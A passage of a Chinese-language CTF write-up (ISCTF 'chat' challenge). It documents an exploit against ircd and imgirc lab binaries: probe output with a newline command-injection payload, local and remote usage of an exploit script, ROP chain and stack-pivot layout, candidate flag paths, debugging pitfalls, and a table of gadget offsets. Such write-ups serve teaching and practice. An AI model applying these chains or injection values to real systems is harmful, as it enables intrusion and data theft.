[2] reject semantics (wrong token)
  reply            b'ircadm 1.3.2 - seccomp: strict (execve/socket disabled)\r\nadmin token: invalid token\r\n'
  reply len        85
  EOF received     yes (peer closed or half-closed)
  write after EOF  accepted (no exception)
  read after write EOF again (RST/closed)

[3] token length handling
  send  300 A + LF -> reply  b'invalid token\r\n'
  send 1022 A + LF -> reply  b'invalid token\r\n'
  send 2000 A + LF -> reply  b'invalid token\r\n'

[4] imgirc BAN injection
  charset accepted (0x21-0xff)  64 bytes
  non-alnum accepted            0x2d 0x5f
  injectable bytes accepted     NONE -> no injection
  attack payload                b'zz\ndelete person probevictim'
    BAN reply                   b'200 OK'
```

不给 `--imgirc` 时第 4 段打印 `skipped`（平台的独立环境不暴露 4344），其余照常，两次 `rc` 都是 0。

### 8.1 本地（20/20）

```bash
cd /home/zerotwo/isctf4/chat
/home/zerotwo/pwn/venv/bin/python exp.py --local --attempts 20
```

每次 `--attempts` 都会：
1. `mkdtemp()` 建全新 rundir，把 `flag` 放进去；
2. 用 `socket.bind(('127.0.0.1',0))` 取两个**随机空闲端口**；
3. 起 `ircd`（`CHAT_RUNDIR`/`IRCD_PORT`/`IMGIRC_PORT` 全显式设，并 `env.pop('IRCADM_TOKEN')` 保证走文件路径）；
4. 等 `$CHAT_RUNDIR/admin.token` 出现且长度 ≥ 32；
5. 起 `imgirc`；
6. 打；跑完销毁 rundir。

实测：

```
run 1: OK ISCTF{localtest}
...
run 20: OK ISCTF{localtest}
TOTAL 20/20
```

单次详细输出：

```
[*] lab up: rundir=/tmp/chatlab-1m5r6fyd ircd=127.0.0.1:41143 imgirc=127.0.0.1:45969
[*] watched=0x7ea9cee7c020 pie=0x7ea9ceea2000 B=0x7ea9cee7c288
    chain=248B path@0x7ea9cee7c400 buf=0x7ea9cee7c588 fds=[4, 5] len=989
FLAG: ISCTF{localtest}
```

### 8.2 远程

```bash
python3 exp.py --remote <HOST> <PORT> --token <32 hex>
```

- 远程分支**只吃 `--token`，代码里不 open 任何本地文件**；
- 没给 token 会直接退出：
  ```
  [-] 远程模式必须给 --token <32 hex>。
      需要平台提供的 admin token，或容器内 $CHAT_RUNDIR/admin.token 的内容。
  ```
- 内置 10 条候选路径（按「最可能」排序，因为附件 zip 里 `flag` 与 `ircd` 同目录，CWD 相对路径 `flag` 排第一）：
  `flag`, `/flag`, `/app/flag`, `/run/chatroom/flag`, `/home/ctf/flag`, `./flag`,
  `/tmp/flag`, `/root/flag`, `/srv/flag`, `/data/flag`（可用 `--flagpath` 覆盖）。

**候选路径为什么要分组轮换**：一条 `open` 分支在命令行里占 `POP_RDI + addr + POP_RAX + SYS_OPEN + SYSCALL` 共 40 字节栈、hex 后 80 字符；而 `create` 命令行硬限 1003 字节（§9.4）。实测：

| 候选数 | 回写 fd 数 | 命令行长度 | 是否放得下 |
|---|---|---|---|
| 1 | 2 | 920 | ✓ |
| 2 | 2 | 1000 | ✓ |
| 3 | 1 | 1000 | ✓ |
| 3 | 2 | 1080 | ✗ |
| 4 | 1 | 1090 | ✗ |

所以一条链最多带 2 个候选 + 2 个回写 fd。**`--paths-per-try` 默认 2**，代码把 10 条候选切成 5 组，按 `--attempts` 轮换（`groups[i % len(groups)]`）。实测 per=2 时 10/10 组都能完整放入预算。

**同一实例只有第一次可靠**（实测 `_wsl/chat_repeat.sh`，同一 lab 上连打 6 次）：

```
same-instance attempt 1 -> b'ISCTF{localtest}'    alive=[True, True]
same-instance attempt 2 -> None                   alive=[True, True]
...
same-instance attempt 6 -> None                   alive=[True, True]
```

原因是 chunk 复用漂移——`msg`/`drop` 之后 `create` 重新 `malloc(0xa60)` 拿到的地址不再等于原 `watched`：

```
att0 watched=0x76474072a020
att1 watched=0x76474072aad0     ← 已漂移，create 不再复用同一块
att2 watched=0x76474072aae0
att3 watched=0x764740728040
```

因此 `watched + 0x10` 这个 `CREATE_DELTA` 关系只在**每个实例的第一次**成立。**远程换组必须开新实例（重启容器），不能在同一实例上重连重试。**

好在一次成功的链会先 `close(0)`，之后的候选即使 `open` 失败也不占 fd，全失败时 `read` 直接返回、`write` 发空数据，**不会让 ircd 崩**（实测 `D 全错 1fd -> None alive=[True,True]`），所以「一条链带多候选」是安全的，只是覆盖数量受预算限制。

### 8.3 完整参数

```
--local                 自起 ircd+imgirc
--remote HOST PORT      远程目标
--token HEX32           admin token（远程必填；本地可省略=读文件）
--rundir DIR            覆盖 CHAT_RUNDIR
--flagpath PATH         指定 flag 路径
--fds 4,5               往哪些 fd 写回结果
--paths-per-try N       远程每次尝试塞进同一条链的候选路径数（默认 2，见 §8.2 预算表）
--attempts N            尝试次数（本地=跑 N 轮全新环境；远程=轮换候选组，每组需新实例）
--probe                 只做被动探测（见 §8.0），需配合 --remote
--imgirc HOST PORT      --probe 时顺带探测 imgirc 的 BAN 注入
--no-imgirc             只起 ircd
--keep                  保留 rundir 不删
--quiet                 静默
```

**`--rundir` 的安全约束**：只有 exp 自己 `mkdtemp()` 出来的目录才会在退出时 `rmtree`。
用 `--rundir /run/chatroom` 指定用户目录时**绝不删除**，且目录里已存在的 `flag` 不会被覆盖：

```
$ mkdir -p /tmp/userdir_test && echo KEEPME > /tmp/userdir_test/important.txt
$ python3 exp.py --local --rundir /tmp/userdir_test --attempts 1
ISCTF{localtest}
$ ls /tmp/userdir_test
admin.token  flag  important.txt  photos
SAFE: important.txt survived
```

---

## 9. 踩坑记录（对复现有用）

### 9.1 用 `connect` 探活会打死 ircd（★ 最坑）

我早期用 `socket.create_connection()` 探活后立刻 `close()`。**ircd 给已关闭的 socket 写 banner 会收到 SIGPIPE，直接进程退出**（实测退出码 `-13`）。

于是"探活成功"本身就是杀手，后续所有连接全部 `Connection refused`。我在这个问题上浪费了几十轮。

**正确做法**：读 `/proc/net/tcp` 判 LISTEN（`st == '0A'`），完全不建立连接。

```python
def port_listening(port):
    for path in ('/proc/net/tcp', '/proc/net/tcp6'):
        with open(path) as f:
            next(f)
            for line in f:
                p = line.split()
                if len(p) < 4 or p[3] != '0A':
                    continue
                if int(p[1].split(':')[1], 16) == port:
                    return True
    return False
```

### 9.2 `create` 复用 chunk 时高 0x10

`msg` 走 `alloc(0xa60, 1)`，`create` 走 `alloc(1, 0xa60)`，是两条不同的调用路径。虽然 `0x2cff` 是 calloc 式 wrapper（`mul` + `jo` 溢出检查），但拿到的 chunk 起始位置差 **0x10**。

GDB 实测 6/6 恒定：

```
watched=0x7ffff7fc3020  create=0x7ffff7fc3030  delta=0x10
全局 [0xe528]（链表头）= 0x7ffff7fc3030 = watched + 0x10
```

**所有 blob 偏移都必须基于这个 0x10 算。** 这个 0x10 就是最初几版 exp「pivot 不生效、notify 直接 rip=0 崩」的全部原因——回调槽在 `watched+0x7d8`，我却按 `+0x7e8` 算，整整差一个 0x10，写进去的值落在回调槽之后 8 字节处。

**而且它只在每个实例的第一次成立**（§8.2 的 chunk 复用漂移实测），所以重试必须开新实例。

### 9.2.1 栈迁移后第一个 word 是 `pop` 的参数，不是 gadget

`0x4d98: mov rsp,[rdi+0x30] ; jmp [rdi+0x38]` 把 `rsp` 设成 `[rdi+0x30]`，然后**跳**到 `[rdi+0x38]`。若 `[rdi+0x38]` 填 `POP_RDI`，那么 `rsp` 指向的第一个 qword 就是 `pop rdi` 要弹的值。

我最初把 `chain[0]` 填成 `path_addr`，`pop rdi` 拿到的是路径地址 → `close(路径地址)` → 关了个非法 fd（`close` 对非法 fd 只是返回 `EBADF`，无害），但真正的问题在后面：`open` 成功返回的 fd 不是 0（因为 0 还是打开的 stdin），而链里 `read(0, ...)` 读的是 stdin —— 一个没人写的管道 → `read` 返回 0 → `write` 发空数据。

**改成 `chain[0] = 0`（`close(0)`）才成立**，这也是 §4.4「fd 必然是 0」的前提。

### 9.3 属性槽位由顺序决定

`create person p1 k0:hex:... k1:hex:... k11:hex:...` —— 名字里的 `k0`/`k11` **毫无意义**，只会写到 slot 0/1/2。必须严格按 `a0`、`a1`、…… `a10` 的顺序发 11 个属性，第 12 个槽（下标 11）由 `a10` 的尾部自然覆盖。而且 `a2..a9` 用 `:x`（1 个字符）占位，省长度。

### 9.4 命令行硬限

`0x3fe`(1022) 之后的部分会走 `0x1aae: ebx=0x1001` 循环被整段丢弃。命令行 989 字节是安全的，超过 1020 就会静默截断成垃圾命令。

### 9.5 gdb 小陷阱

- pwndbg 下 `set $base = ...` 会报 `Cannot overwrite convenience function base`（`base` 是内置 convenience function），换个名字如 `$ib`。
- pwndbg 下 `gdb.execute('info proc mappings')` 解析会抛 `invalid literal for int() with base 16`，直接读 `/proc/<pid>/maps`。
- 事件回调里反复 `gdb.execute('continue')` 会 `RecursionError: maximum recursion depth exceeded`。
- `catch syscall openat` + `$_syscall_name` 在 pwndbg 下报 `Value can't be converted to integer`，用静态字符串搜索代替。
- **本机 `ptrace_scope` 不允许 attach**（`gdb -p <pid>` 报 `ptrace: Inappropriate ioctl for device`），必须用 `gdb --args ./ircd` **启动**目标，脚本里 `gdb.execute('starti')` 后再从 `/proc/<pid>/maps` 解析基址。
- `gdb -q -batch -p $PID -x script.py` 会被 gdb 当成"可执行文件"（报 `not in executable format` / `Illegal process-id: -x`）；`-x` 必须放在 `--args` 之前，即 `gdb -q -batch -x script.py --args ./ircd`。
- **`grep '$...' | head -N` 管道会吃掉 gdb 的输出**（head 提前关闭管道 → SIGPIPE → gdb 被杀，只能看到前几行）。改成重定向到文件再 `grep`。
- 用 `/proc/net/tcp` 最后一列当 pid 是错的，那是 inode。正确做法是遍历 `/proc/[0-9]*`，比对 `readlink /proc/<pid>/cwd` 与 `readlink /proc/<pid>/exe`。
- **musl 的 canary 低字节不是 0x00**（实测 0x5f / 0x2c），别用 glibc 的 LSB 判据，直接和 `fs:0x28` 比。

---

## 10. 附录：关键偏移速查

### ircd

```
0x1001  pop rax ; ret                 (58 c3)
0x12b9  pop rdi ; ret                 (5f c3)
0x5332  pop rsi ; ret                 (5e c3)
0x8f5b  syscall ; ret                 (0f 05 c3)
0x4d98  mov rsp,[rdi+0x30] ; jmp [rdi+0x38]   (48 8b 67 30 ff 67 38)

0x18b0  每连接线程入口（banner / token / 命令循环）
0x19e2  命令分派起点（post-auth）
0x1b2c  认证失败（send + close + ret）
0x1f78  create 属性循环（cmp esi,0xf; jg）
0x1fe6  create 值槽计算（shl rax,7）
0x1fee  hex: 前缀判断
0x25e5  watch（fs-0x88 = obj）
0x2626  msg 分配（alloc(0xa60,1) + 回调 0x17b0）
0x2704  drop（清 slot + free，不动 fs-0x88）
0x276e  notify（call qword ptr [rax+0x7d8]）
0x287a  "watch=%p\r\n"
0x2cff  calloc 式 wrapper
0x2dc6  free
0x5595  snprintf
0x79da  strcmp
0x90f1  read
0x911c  write
0x9073  close

0xe4a0  全局 token 字符串（32 字符 + NUL @0xe4c0）
0xe528  对象链表头
0xe540  admin.token 路径缓冲
0xb600  seccomp BPF 白名单（38 × dword）
```

### imgirc

```
0x1010  main（串行 accept）
0x15b0  token 加载
0x16f0  名字校验（1..32，字符位图）
0x1770  连 ircd 发命令（等待 "admin token: " 13 字节）
0x1930  命令处理（PING / PUTIMG / BAN）
0x1a68  PUTIMG 分支（sscanf "%63s %ld"）
0x1e06  IRCI v2 容器解析入口
0x1fa6  IHDR（chunklen==6, w/h ∈ 1..4096, bitdepth 8, colortype 0）
0x1f93  IDAT（存指针 + 长度）
0x1feb  IEND（chunklen==0，`imul eax,r13d` + `movzx eax,ax` 截断 16 位）
0x2038  open("/dev/urandom")
0x20cc  snprintf("%s/%s.bmp")
0x2100  BMP 头（clamp 0x80，宽高只写 1 字节）
0x21d1  像素填充
0x2237  open(target, O_WRONLY|O_CREAT|O_TRUNC, 0644)
0x2290  收尾（close/free/"200 %s"/exit(0)）

0xf180  当前 slot（dword）
0xf184  记录数量（dword）
0xf1a0  记录数组起点（每条 0x28）
0xfba0  CRC32 表（1024 B）
0xffa0  photos 路径缓冲（256 B）
0x100a0 全局 token 缓冲（0xa0，BAN 分支用）
```
